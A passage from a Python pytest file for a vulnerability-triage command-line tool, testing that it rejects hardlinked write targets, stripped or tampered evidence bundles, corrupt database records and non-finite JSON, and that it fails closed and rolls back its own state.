    assert run_verify_command(get_args(["verify", "--portable", str(tampered_tar)])) == 1

    # 6. F-PR-01: MCP rejects POSIX regular-file hardlinks (st_nlink > 1) on export & decision targets (never dirs!)
    if os.name == "posix":
        disp = McpToolDispatcher(
            McpServerConfig(
                db_path=db_path,
                allow_write=True,
                workspace_root=ws_dir,
                decisions_path=ws_dir / "decisions.yaml",
            )
        )
        victim_exp = ws_dir / "victim_export.txt"
        victim_exp.write_text("SACRED_EXPORT_DATA\n", encoding="utf-8")
        hl_exp = ws_dir / "hardlinked_export.md"
        os.link(victim_exp, hl_exp)

        with pytest.raises(FilePathError, match="hardlink"):
            disp._atomic_write_text_pfh(hl_exp, "OVERWRITTEN\n", label="Test Export")
        assert victim_exp.read_text(encoding="utf-8") == "SACRED_EXPORT_DATA\n"

        exp_res = disp.call_tool(
            "vpp_export_dossier",
            {"run_id": "run-pr07", "format": "dossier-md", "output_path": str(hl_exp)},
        )
        assert exp_res["isError"] is True
        assert "hardlink" in str(exp_res["structuredContent"]["error"]).lower()
        assert victim_exp.read_text(encoding="utf-8") == "SACRED_EXPORT_DATA\n"

        victim_dec = ws_dir / "victim_dec.txt"
        victim_dec.write_text("SACRED_DECISION_DATA\n", encoding="utf-8")
        hl_frag = ws_dir / "hardlinked_frag.yaml"
        os.link(victim_dec, hl_frag)
        frag_res = disp.call_tool(
            "vpp_propose_deferral",
            {
                "asset_pattern": "edge-api-01.prod.test",
                "cve_or_rule_id": "CVE-2024-3094",
                "status": "deferred",
                "rationale": "Hardlink test",
                "owner": "secops@acme.test",
                "expires_at": _future_iso_date(60),
                "assumptions": {"in_kev": True, "internet_facing": True},
                "output_fragment": str(hl_frag),
            },
        )
        assert frag_res["isError"] is True
        assert "hardlink" in str(frag_res["structuredContent"]["error"]).lower()
        assert victim_dec.read_text(encoding="utf-8") == "SACRED_DECISION_DATA\n"

        # Hardlinked decisions.yaml MUST also be refused by vpp_propose_deferral
        hl_dec = ws_dir / "decisions.yaml"
        os.link(victim_dec, hl_dec)
        dec_hl_res = disp.call_tool(
            "vpp_propose_deferral",
            {
                "asset_pattern": "edge-api-01.prod.test",
                "cve_or_rule_id": "CVE-2024-3094",
                "status": "deferred",
                "rationale": "Hardlinked decisions.yaml test",
                "owner": "secops@acme.test",
                "expires_at": _future_iso_date(60),
                "assumptions": {"in_kev": True, "internet_facing": True},
            },
        )
        assert dec_hl_res["isError"] is True
        assert "hardlink" in str(dec_hl_res["structuredContent"]["error"]).lower()
        assert victim_dec.read_text(encoding="utf-8") == "SACRED_DECISION_DATA\n"

        # Directory target (st_nlink >= 2 on POSIX) MUST succeed and NOT be rejected as hardlink
        normal_frag_dir = ws_dir / "normal_frags.d"
        normal_frag_dir.mkdir(parents=True, exist_ok=True)
        dir_res = disp.call_tool(
            "vpp_propose_deferral",
            {
                "asset_pattern": "edge-api-01.prod.test",
                "cve_or_rule_id": "CVE-2024-3094",
                "status": "deferred",
                "rationale": "Directory target check",
                "owner": "secops@acme.test",
                "expires_at": _future_iso_date(60),
                "assumptions": {"in_kev": True, "internet_facing": True},
                "fragment_dir": str(normal_frag_dir),
            },
        )
        assert dir_res["isError"] is False
        assert dir_res["structuredContent"]["status"] == "fragment_written"


def test_verify_and_defer_reject_bundle_missing_sealed_triage_plan_without_mocks(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """F-PR-03-BYPASS: Unmocked multi-target dir & .tar.gz missing triage_plan.json fail closed across verify, defer, and DB promote."""
    import shutil
    import tarfile

    import vulnparse_pin.cli.subcommands.triage_pack_verify_cmd as tpv_mod
    from vulnparse_pin.triage.packager import (
        _canonical_manifest_body_bytes,
        verify_triage_evidence_bundle,
    )

    monkeypatch.chdir(tmp_path)
    ws_dir = tmp_path / "ws_noplan_unmocked"
    ws_dir.mkdir(parents=True, exist_ok=True)
    db_path = _seed_bod_workspace_db(
        ws_dir / "ws_noplan.vpp.db", run_id="run-noplan", include_second_asset=True
    )

    # Add second 3-day finding CVE-2024-2222 on ast-internal-02 (host B) while ast-edge-linux-01 (host A) has CVE-2024-3094
    with VppDatabase(db_path, read_only=False) as rw_db:
        rw_db.execute(
            """
            INSERT OR REPLACE INTO findings (
                run_id, finding_id, asset_id, scoring_track, primary_cve,
                cves_json, cwes_json, title, description, solution, affected_port,
                protocol, service_name, location_uri, package_purl, scanner_severity,
                detection_mode, signal_reliability, source_format
            ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
            """,
            [
                "run-noplan",
                "f-3day-hostb-02",
                "ast-internal-02",
                "cve_threat",
                "CVE-2024-2222",
                json.dumps(["CVE-2024-2222"]),
                json.dumps(["CWE-787"]),
                "Host B 3-day RCE",
                "Second asset 3-day KEV finding",
                "Patch Host B",
                443,
                "tcp",
                "https",
                "https://internal-db-02.corp.test/",
                "pkg:deb/debian/openssl@3.0.11",
                "Critical",
                "credentialed_host",
                1.0,
                "nessus",
            ],
        )
        rw_db.execute(
            "INSERT OR IGNORE INTO finding_cves (run_id, finding_id, cve_id) VALUES (?, ?, ?)",
            ["run-noplan", "f-3day-hostb-02", "CVE-2024-2222"],
        )
        rw_db.execute(
            """
            INSERT OR REPLACE INTO scores (
                run_id, finding_id, asset_id, scoring_track,
                raw_risk_score, operational_score, risk_band, score_trace_json
            ) VALUES (?, ?, ?, ?, ?, ?, ?, ?)
            """,
            [
                "run-noplan",
                "f-3day-hostb-02",
                "ast-internal-02",
                "cve_threat",
                9.5,
                9.6,
                "Critical",
                json.dumps({"cvss_score": 9.8, "epss_score": 0.9, "in_kev": True, "primary_cve": "CVE-2024-2222"}),
            ],
        )
        rw_db.execute(
            """
            INSERT OR REPLACE INTO triage_decisions (
                run_id, finding_id, asset_id, profile, priority_tier, oal_compat,
                ssvc_action, sla_bucket, sla_days, decision_status, assumed_state_json,
                rationale_summary
            ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
            """,
            [
                "run-noplan",
                "f-3day-hostb-02",
                "ast-internal-02",
                "bod-26-04",
                "P1",
                "OAL-1",
                "Act",
                "3-day + Forensic Triage",
                3,
                "active",
                "{}",
                "BOD 26-04 3-day forensic triage required",
            ],
        )

    # Record a PLANNED triage_runs row in DB
    plan_dir = ws_dir / "plan_multi"
    assert (
        run_triage_command(
            get_args(["triage", "plan", "--portable", "--db", str(db_path), "--output-dir", str(plan_dir)])
        )
        == 0
    )
    plan_obj = json.loads((plan_dir / "triage_plan.json").read_text(encoding="utf-8"))
    assert len(plan_obj["targets"]) == 2
    arts_dir = _write_collected_artifacts_for_plan(plan_obj, ws_dir / "arts_multi", mode="clean")

    # Pack a genuine clean bundle directory
    orig_ev_dir = ws_dir / "ev_valid"
    pack_triage_evidence(plan=plan_obj, artifacts_source=arts_dir, output_dir=orig_ev_dir)

    # Strip triage_plan.json from a copied dir and cleanly recompute SHA256SUMS + manifest digests
    stripped_dir = ws_dir / "ev_stripped_plan"
    shutil.copytree(orig_ev_dir, stripped_dir)
    (stripped_dir / "triage_plan.json").unlink()
    kept_sum_lines = [
        line
        for line in (stripped_dir / "SHA256SUMS").read_text(encoding="utf-8").splitlines()
        if not line.strip().endswith("  triage_plan.json")
    ]
    new_sums_bytes = ("\n".join(kept_sum_lines) + "\n").encode("utf-8")
    (stripped_dir / "SHA256SUMS").write_bytes(new_sums_bytes)

    manifest_obj = json.loads((stripped_dir / "triage_evidence_manifest.json").read_text(encoding="utf-8"))
    canonical_body = _canonical_manifest_body_bytes(manifest_obj)
    manifest_obj["integrity"]["payload_sha256"] = hashlib.sha256(canonical_body).hexdigest()
    manifest_obj["integrity"]["sha256sums_sha256"] = hashlib.sha256(new_sums_bytes).hexdigest()
    (stripped_dir / "triage_evidence_manifest.json").write_text(
        json.dumps(manifest_obj, indent=2, sort_keys=True, ensure_ascii=True, allow_nan=False) + "\n",
        encoding="utf-8",
    )

    # Also build a matching stripped .tar.gz archive
    stripped_tgz = ws_dir / "ev_stripped_plan.tar.gz"
    with tarfile.open(stripped_tgz, "w:gz") as tf:
        for fpath in sorted(stripped_dir.rglob("*")):
            if fpath.is_file():
                tf.add(fpath, arcname=fpath.relative_to(stripped_dir).as_posix())

    # Unmocked assertions across BOTH stripped dir and stripped .tar.gz
    for idx, bundle_target in enumerate((stripped_dir, stripped_tgz)):
        vres = verify_triage_evidence_bundle(bundle_target)
        assert vres["integrity_ok"] is False
        assert vres["verified"] is False
        assert vres.get("plan") is None

        # Cross-target defer attempt (assetA + Host B's CVE-2024-2222) MUST fail closed with exit 2
        bad_frag = ws_dir / f"cross_pair_{idx}.yaml"
        with pytest.raises(VppError) as exc_def:
            run_defer_command(
                get_args(
                    [
                        "defer",
                        "--portable",
                        "--asset",
                        "edge-api-01.prod.test",
                        "--id",
                        "CVE-2024-2222",
                        "--status",
                        "deferred",
                        "--rationale",
                        "Stripped plan cross-target bypass attempt",
                        "--owner",
                        "secops@acme.test",
                        "--output-fragment",
                        str(bad_frag),
                        "--triage-manifest",
                        str(bundle_target),
                    ]
                )
            )
        assert exc_def.value.exit_code == 2
        assert not bad_frag.exists()

        # `vpp triage verify --db` on PLANNED DB row MUST fail closed (exit code 1) and keep status PLANNED
        try:
            rc_ver = run_triage_command(
                get_args(["triage", "verify", "--portable", str(bundle_target), "--db", str(db_path)])
            )
        except VppError as exc_ver:
            rc_ver = exc_ver.exit_code
        assert rc_ver == 1

    # Direct `_record_triage_evidence_to_db(..., plan=None, status="VERIFIED")` on existing PLANNED row MUST raise VppError(exit_code=1)
    logger = LoggerWrapper(log_file=str(tmp_path / "noplan_rec.log"))
    pfh = PermFileHandler(logger, root_dir=ws_dir, allowed_roots=[ws_dir])
    with pytest.raises(VppError) as exc_rec:
        tpv_mod._record_triage_evidence_to_db(
            db_path=db_path,
            run_id="run-noplan",
            triage_id=plan_obj["triage_id"],
            plan=None,
            manifest=manifest_obj,
            status="VERIFIED",
            event_type="TRIAGE_EVIDENCE_VERIFIED",
            bundle_path=str(stripped_dir),
            pfh=pfh,
            require_existing_digest_match=True,
            hmac_verified=False,
        )
    assert exc_rec.value.exit_code == 1
    with VppDatabase(db_path, read_only=True) as ro_db:
        row_after = get_triage_run(ro_db, triage_id=plan_obj["triage_id"], run_id="run-noplan")
        assert row_after is not None
        assert row_after["status"] == "PLANNED"
        assert row_after["verdict"] is None


def test_diff_without_decisions_enforces_bod_3day_db_attestation_and_corrupt_json_fail_closed(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """F-PR-04-BYPASS: vpp diff WITHOUT --decisions enforces BOD 26-04 3-day DB triage attestation and corrupt JSON fail-closed."""
    monkeypatch.chdir(tmp_path)
    db_path = tmp_path / "ws_pr04_nodec.vpp.db"
    _seed_bod_workspace_db(db_path, run_id="r-base", created_at_utc="2026-06-01T00:00:00Z")
    _seed_bod_workspace_db(db_path, run_id="r-target", created_at_utc="2026-06-02T00:00:00Z")
    future_exp = _future_iso_date(90)
    clean_tid = "trg_v1_abcdef0123456789"
    clean_sha = "sha256:" + "c" * 64

    valid_assumed_json = json.dumps(
        {
            "decision_id": "dec-nodec-3day",
            "assumed_state": {"in_kev": True, "internet_facing": True},
            "expires_at": future_exp,
            "forensic_evidence": {
                "triage_id": clean_tid,
                "manifest_sha256": clean_sha,
                "verdict": VERDICT_CLEAN,
            },
        }
    )

    def _put_tr(
        tid: str,
        *,
        status: str,
        verdict: str,
        sha: str,
        ts: str,
    ) -> None:
        with VppDatabase(db_path, read_only=False) as rw_db:
            rw_db.execute(
                """
                INSERT OR REPLACE INTO triage_runs (
                    triage_id, run_id, handoff_id, created_at_utc, updated_at_utc,
                    schema_version, status, verdict, selector_json,
                    target_asset_ids_json, target_finding_ids_json, playbook_ids_json,
                    routing_trace_json, plan_sha256, manifest_sha256, plan_json,
                    manifest_json, bundle_path, ioc_hit_count, metadata_json
                ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
                """,
                [
                    tid,
                    "r-target",
                    None,
                    ts,
                    ts,
                    "TriagePlan@1.0",
                    status,
                    verdict,
                    "{}",
                    json.dumps(["ast-edge-linux-01"]),
                    json.dumps(["f-3day-linux-01"]),
                    json.dumps(["linux_os_baseline"]),
                    "{}",
                    "sha256:" + "0" * 64,
                    sha,
                    json.dumps({"triage_id": tid, "run_id": "r-target"}),
                    json.dumps({"triage_id": tid, "run_id": "r-target"}),
                    None,
                    1 if verdict == VERDICT_SUSPICIOUS else 0,
                    "{}",
                ],
            )

    def _set_target_dec(status: str, assumed_raw: str) -> None:
        with VppDatabase(db_path, read_only=False) as rw_db:
            rw_db.execute(
                "UPDATE triage_decisions SET decision_status = ?, decision_id = 'dec-nodec-3day', "
                "assumed_state_json = ? WHERE run_id = 'r-target' AND finding_id = 'f-3day-linux-01'",
                [status, assumed_raw],
            )

    diff_cli_args = [
        "diff",
        "--portable",
        "r-base",
        "r-target",
        "--db",
        str(db_path),
        "--fail-on",
        "stale-assumption",
    ]

    # 1. Happy Path: valid deferred_valid + matching VERIFIED CLEAN triage_runs -> exit 0
    _set_target_dec("deferred_valid", valid_assumed_json)
    _put_tr(clean_tid, status="VERIFIED", verdict=VERDICT_CLEAN, sha=clean_sha, ts="2026-06-02T01:00:00Z")
    with VppDatabase(db_path, read_only=True) as ro_db:
        rep_ok = DiffEngine(ro_db).compare("r-base", "r-target")
        assert rep_ok.invalidated_assumptions == []
        assert evaluate_fail_gate(rep_ok, "stale-assumption") == 0
    assert run_diff_command(get_args(diff_cli_args)) == 0

    # 2. Removed triage_runs row -> MUST invalidate fail-closed (forensic_triage_unregistered) & exit 2
    with VppDatabase(db_path, read_only=False) as rw_db:
        rw_db.execute("DELETE FROM triage_runs WHERE run_id = 'r-target'")
    with VppDatabase(db_path, read_only=True) as ro_db:
        rep_del = DiffEngine(ro_db).compare("r-base", "r-target")
        assert len(rep_del.invalidated_assumptions) == 1
        assert rep_del.invalidated_assumptions[0].decision_status == "deferred_invalidated"
        assert "forensic_triage_unregistered" in rep_del.invalidated_assumptions[0].violated_predicates
    assert run_diff_command(get_args(diff_cli_args)) == 2

    # 3. Mutated digest in triage_runs -> forensic_triage_digest_mismatch & exit 2
    _put_tr(clean_tid, status="VERIFIED", verdict=VERDICT_CLEAN, sha="sha256:" + "d" * 64, ts="2026-06-02T01:00:00Z")
    with VppDatabase(db_path, read_only=True) as ro_db:
        rep_mut = DiffEngine(ro_db).compare("r-base", "r-target")
        assert len(rep_mut.invalidated_assumptions) == 1
        assert "forensic_triage_digest_mismatch" in rep_mut.invalidated_assumptions[0].violated_predicates
    assert run_diff_command(get_args(diff_cli_args)) == 2

    # 4. Restored CLEAN + competing SUSPICIOUS_ESCALATE_IR row -> forensic_triage_not_clean & exit 2
    _put_tr(clean_tid, status="VERIFIED", verdict=VERDICT_CLEAN, sha=clean_sha, ts="2026-06-02T01:00:00Z")
    _put_tr(
        "trg_v1_9999888877776666",
        status="PACKED",
        verdict=VERDICT_SUSPICIOUS,
        sha="sha256:" + "e" * 64,
        ts="2026-06-02T00:30:00Z",
    )
    with VppDatabase(db_path, read_only=True) as ro_db:
        rep_susp = DiffEngine(ro_db).compare("r-base", "r-target")
        assert len(rep_susp.invalidated_assumptions) == 1
        assert "forensic_triage_not_clean" in rep_susp.invalidated_assumptions[0].violated_predicates
    assert run_diff_command(get_args(diff_cli_args)) == 2

    # 5. Corrupt assumed_state_json "{corrupt" -> corrupt_assumed_state_json + forensic_triage_missing & exit 2
    with VppDatabase(db_path, read_only=False) as rw_db:
        rw_db.execute("DELETE FROM triage_runs WHERE triage_id = 'trg_v1_9999888877776666'")
    _set_target_dec("deferred_valid", "{corrupt")
    with VppDatabase(db_path, read_only=True) as ro_db:
        rep_corrupt = DiffEngine(ro_db).compare("r-base", "r-target")
        assert len(rep_corrupt.invalidated_assumptions) == 1
        inv_c = rep_corrupt.invalidated_assumptions[0]
        assert inv_c.decision_status == "deferred_invalidated"
        assert "corrupt_assumed_state_json" in inv_c.violated_predicates
    assert run_diff_command(get_args(diff_cli_args)) == 2

    # 6. Empty assumed_state_json "{}" on mitigated 3-day BOD finding -> mitigated_invalidated + forensic_triage_missing & exit 2
    _set_target_dec("mitigated", "{}")
    with VppDatabase(db_path, read_only=True) as ro_db:
        rep_empty = DiffEngine(ro_db).compare("r-base", "r-target")
        assert len(rep_empty.invalidated_assumptions) == 1
        inv_e = rep_empty.invalidated_assumptions[0]
        assert inv_e.decision_status == "mitigated_invalidated"
        assert "forensic_triage_missing" in inv_e.violated_predicates
    assert run_diff_command(get_args(diff_cli_args)) == 2

    # 7. F-PR-11: Non-RFC-8259 NaN/Infinity in assumed_state_json -> corrupt_assumed_state_json & safe allow_nan=False serialization
    from vulnparse_pin.cli.subcommands.diff_assumptions import _re_evaluate_stored_triage_assumptions

    for non_finite_raw in ('{"max_epss": NaN}', '{"max_cvss": Infinity}'):
        _set_target_dec("deferred_valid", non_finite_raw)
        with VppDatabase(db_path, read_only=False) as rw_db:
            rep_nf = DiffEngine(rw_db).compare("r-base", "r-target", persist=True)
            assert len(rep_nf.invalidated_assumptions) == 1
            inv_nf = rep_nf.invalidated_assumptions[0]
            assert inv_nf.decision_status == "deferred_invalidated"
            assert "corrupt_assumed_state_json" in inv_nf.violated_predicates
            assert inv_nf.assumed_state == {}
            serialized = json.dumps(rep_nf.to_dict(), allow_nan=False)
            assert "corrupt_assumed_state_json" in serialized
            _re_evaluate_stored_triage_assumptions(rw_db, "r-target", "r-target")
            da_row = rw_db.execute(
                "SELECT decision_status, assumed_state_json FROM triage_decisions "
                "WHERE run_id = 'r-target' AND finding_id = 'f-3day-linux-01'"
            ).fetchone()
            assert da_row is not None and da_row[0] == "deferred_invalidated"
            da_parsed = json.loads(str(da_row[1]))
            assert "corrupt_assumed_state_json" in da_parsed["violated_predicates"]
            json.dumps(da_parsed, allow_nan=False)


def test_cli_pack_with_db_and_emit_decision_fragment_inconclusive_rolls_back_all_state(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """F-PR-07-ROLLBACK: vpp triage pack --db --emit-decision-fragment rolls back ALL state on INCONCLUSIVE, SUSPICIOUS, and unwritable DB."""
    import vulnparse_pin.cli.commands as cli_cmds_mod
    import vulnparse_pin.cli.subcommands.triage_pack_verify_cmd as tpv_mod

    monkeypatch.chdir(tmp_path)
    ws_dir = tmp_path / "ws_pack_rb_all"
    ws_dir.mkdir(parents=True, exist_ok=True)
    db_path = _seed_bod_workspace_db(ws_dir / "ws_rb_all.vpp.db", run_id="run-rball")

    plan_dir = ws_dir / "plan_rball"
    assert (
        run_triage_command(
            get_args(["triage", "plan", "--portable", "--db", str(db_path), "--output-dir", str(plan_dir)])
        )
        == 0
    )
    plan_obj = json.loads((plan_dir / "triage_plan.json").read_text(encoding="utf-8"))
    triage_id = plan_obj["triage_id"]

    with VppDatabase(db_path, read_only=True) as ro_db:
        ledger_before = int(
            ro_db.execute("SELECT COUNT(*) FROM ledger_events WHERE run_id = 'run-rball'").fetchone()[0]
        )

    # 1. Both INCONCLUSIVE and SUSPICIOUS with --db + --archive + --emit-decision-fragment MUST exit 2 and roll back ALL FS + DB state
    for mode in ("inconclusive", "suspicious"):
        arts_dir = _write_collected_artifacts_for_plan(plan_obj, ws_dir / f"arts_{mode}", mode=mode)
        out_dir = ws_dir / f"ev_{mode}"
        archive_path = ws_dir / f"ev_{mode}.tar.gz"
        frags_dir = ws_dir / f"frags_{mode}.d"
        with pytest.raises(VppError) as exc_nonclean:
            run_triage_command(
                get_args(
                    [
                        "triage",
                        "pack",
                        "--portable",
                        "--plan",
                        str(plan_dir / "triage_plan.json"),
                        "--db",
                        str(db_path),
                        "--artifacts-dir",
                        str(arts_dir),
                        "--output-dir",
                        str(out_dir),
                        "--archive",
                        str(archive_path),
                        "--emit-decision-fragment",
                        str(frags_dir),
                    ]
                )
            )
        assert exc_nonclean.value.exit_code == 2
        assert not out_dir.exists()
        assert not archive_path.exists()
        assert not frags_dir.exists()
        with VppDatabase(db_path, read_only=True) as ro_db:
            tr_row = get_triage_run(ro_db, triage_id=triage_id, run_id="run-rball")
            assert tr_row is not None
            assert tr_row["status"] == "PLANNED"
            assert tr_row["verdict"] is None
            assert tr_row["manifest_sha256"] is None
            ledger_now = int(
                ro_db.execute("SELECT COUNT(*) FROM ledger_events WHERE run_id = 'run-rball'").fetchone()[0]
            )
            assert ledger_now == ledger_before

    # 2. Unwritable DB on `vpp triage pack --db` with clean artifacts MUST fail closed (exit 1) and roll back out_dir + archive
    clean_arts = _write_collected_artifacts_for_plan(plan_obj, ws_dir / "arts_clean_ro", mode="clean")
    ro_out_dir = ws_dir / "ev_ro_db"
    ro_archive = ws_dir / "ev_ro_db.tar.gz"
    with monkeypatch.context() as mp:
        mp.setattr(cli_cmds_mod, "_is_db_path_writable", lambda _p: False)
        mp.setattr(tpv_mod, "_is_db_path_writable", lambda _p: False)
        with pytest.raises(VppError) as exc_ro_pack:
            run_triage_command(
                get_args(
                    [
                        "triage",
                        "pack",
                        "--portable",
                        "--plan",
                        str(plan_dir / "triage_plan.json"),
                        "--db",
                        str(db_path),
                        "--artifacts-dir",
                        str(clean_arts),
                        "--output-dir",
                        str(ro_out_dir),
                        "--archive",
                        str(ro_archive),
                    ]
                )
            )
    assert exc_ro_pack.value.exit_code == 1
    assert not ro_out_dir.exists()
    assert not ro_archive.exists()
    with VppDatabase(db_path, read_only=True) as ro_db:
        tr_row = get_triage_run(ro_db, triage_id=triage_id, run_id="run-rball")
        assert tr_row is not None and tr_row["status"] == "PLANNED"

    # 3. F-PR-12: _rollback_pack_fs_target treats untouched >16 MiB pre-existing file as clean no-op,
    #    while still failing loudly with ValueError if that >16 MiB file was modified or removed.
    from vulnparse_pin.cli.subcommands.triage_cmd import (
        _rollback_pack_fs_target,
        _snapshot_pack_fs_target,
    )

    big_dir = ws_dir / "big_preexisting_dir"
    big_dir.mkdir(parents=True, exist_ok=True)
    big_file = big_dir / "huge_existing.bin"
    with big_file.open("wb") as bfh:
        bfh.truncate(17 * 1024 * 1024)
    snap_dir = _snapshot_pack_fs_target(big_dir, is_dir=True, label="Triage evidence output directory")
    assert snap_dir["pre_bytes"][big_file][0] is None
    assert big_file in snap_dir["pre_identities"]

    # Newly created sibling file is removed while untouched >16 MiB file succeeds as clean no-op
    new_sibling = big_dir / "partial_new.txt"
    new_sibling.write_text("partial\n", encoding="utf-8")
    _rollback_pack_fs_target(snap_dir)
    assert not new_sibling.exists()
    assert big_file.is_file() and big_file.stat().st_size == 17 * 1024 * 1024

    # Single-file snapshot of untouched >16 MiB file is also a clean no-op
    snap_single = _snapshot_pack_fs_target(big_file, is_dir=False, label="Triage evidence archive")
    _rollback_pack_fs_target(snap_single)
    assert big_file.is_file() and big_file.stat().st_size == 17 * 1024 * 1024

    # Modifying the >16 MiB file MUST still raise ValueError loudly
    with big_file.open("ab") as bfh:
        bfh.write(b"X")
    with pytest.raises(ValueError, match="Missing rollback snapshot bytes"):
        _rollback_pack_fs_target(snap_dir)
    with pytest.raises(ValueError, match="Missing rollback snapshot bytes"):
        _rollback_pack_fs_target(snap_single)

    # Removing the >16 MiB file MUST also raise ValueError loudly
    big_file.unlink()
    with pytest.raises(ValueError, match="Missing rollback snapshot bytes"):
        _rollback_pack_fs_target(snap_dir)


def test_cli_triage_plan_and_handoff_reject_non_finite_json_constants(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """FV3-03: --plan and --handoff JSON files containing NaN/Infinity fail closed at parse time."""
    import vulnparse_pin.cli.subcommands.triage_cmd as triage_cmd_mod
    import vulnparse_pin.cli.subcommands.triage_pack_verify_cmd as tpv_mod

    monkeypatch.chdir(tmp_path)
    ws_dir = tmp_path / "ws_fv303"
    ws_dir.mkdir(parents=True, exist_ok=True)
    db_path = _seed_bod_workspace_db(ws_dir / "ws_fv303.vpp.db", run_id="run-fv303")
    logger = LoggerWrapper(log_file=str(tmp_path / "fv303.log"))
    pfh = PermFileHandler(logger, root_dir=ws_dir, allowed_roots=[ws_dir])

    for idx, bad_token in enumerate(("NaN", "Infinity", "-Infinity")):
        bad_plan = ws_dir / f"bad_plan_{idx}.json"
        bad_plan.write_text(
            f'{{"schema_version": "TriagePlan@1.0", "triage_id": "trg_v1_0123456789abcdef", "run_id": "run-fv303", "score": {bad_token}}}\n',
            encoding="utf-8",
        )
        with pytest.raises(VppError, match="Non-finite JSON constant") as exc_lp:
            triage_cmd_mod._load_plan_for_pack(
                str(bad_plan),
                db_arg=None,
                pfh=pfh,
                auth_db_fn=lambda *_a, **_kw: db_path,
                db_cls=VppDatabase,
                triage_id_re=tpv_mod._TRIAGE_ID_RE,
                get_triage_run_fn=get_triage_run,
            )
        assert exc_lp.value.exit_code == 1

        bad_handoff = ws_dir / f"bad_handoff_{idx}.json"
        bad_handoff.write_text(
            f'{{"schema_version": "RemediationHandoff@1.0", "handoff_id": "hof_v1_0123456789abcdef", "risk": {bad_token}}}\n',
            encoding="utf-8",
        )
        with pytest.raises(VppError, match="Non-finite JSON constant") as exc_lh:
            triage_cmd_mod._resolve_handoff_arg(str(bad_handoff), pfh)
        assert exc_lh.value.exit_code == 1

    # End-to-end CLI `vpp triage pack --plan` and `vpp triage plan --handoff` fail closed before touching output dirs
    pack_out = ws_dir / "pack_out_should_not_exist"
    with pytest.raises(VppError, match="Non-finite JSON constant") as exc_cli_pack:
        run_triage_command(
            get_args(
                [
                    "triage",
                    "pack",
                    "--portable",
                    "--plan",
                    str(ws_dir / "bad_plan_0.json"),
                    "--artifacts-dir",
                    str(ws_dir / "nonexistent_arts"),
                    "--output-dir",
                    str(pack_out),
                ]
            )
        )
    assert exc_cli_pack.value.exit_code == 1
    assert not pack_out.exists()

    plan_out = ws_dir / "plan_out_should_not_exist"
    with pytest.raises(VppError, match="Non-finite JSON constant") as exc_cli_plan:
        run_triage_command(
            get_args(
                [
                    "triage",
                    "plan",
                    "--portable",
                    "--db",
                    str(db_path),
                    "--handoff",
                    str(ws_dir / "bad_handoff_1.json"),
                    "--output-dir",
                    str(plan_out),
                ]
            )
        )
    assert exc_cli_plan.value.exit_code == 1
    assert not plan_out.exists()






